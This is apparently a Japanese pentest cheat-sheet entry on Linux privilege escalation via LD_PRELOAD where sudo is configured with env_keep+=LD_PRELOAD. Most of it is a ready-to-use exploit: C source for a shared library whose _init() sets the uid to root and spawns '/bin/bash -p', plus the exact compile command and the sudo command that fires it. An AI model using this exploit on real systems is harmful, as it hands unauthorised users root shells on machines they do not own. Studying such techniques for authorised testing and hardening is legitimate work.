# LD_PRELOAD ライブラリプリロードによる権限昇格

## Message
sudo実行が許可されているコマンドを利用した権限昇格テクニック。

`LD_PRELOAD` に指定した共有ライブラリは、対象プログラムより先にロードされる。
その `_init()`（またはconstructor）を利用してroot権限でシェルを起動する。
[[library_path]] の `LD_LIBRARY_PATH` 版と対になる手法。

前提条件:
- `sudo -l` で `env_keep+=LD_PRELOAD` が設定されている
  （通常 `env_reset` により LD_PRELOAD は除去されるため）

## Code

```c
/*
 * 1. コンパイル
 * gcc -fPIC -shared -nostartfiles -o /tmp/preload.so ./preload.c
 *
 * 2. LD_PRELOADを指定して、sudoコマンド実行
 * sudo LD_PRELOAD=/tmp/preload.so find
 */

#define _GNU_SOURCE

#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>

#include <unistd.h>

void _init() {
        unsetenv("LD_PRELOAD");
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

## Tag

priv, linux, sudo, LD_PRELOAD, shared-library, hijack
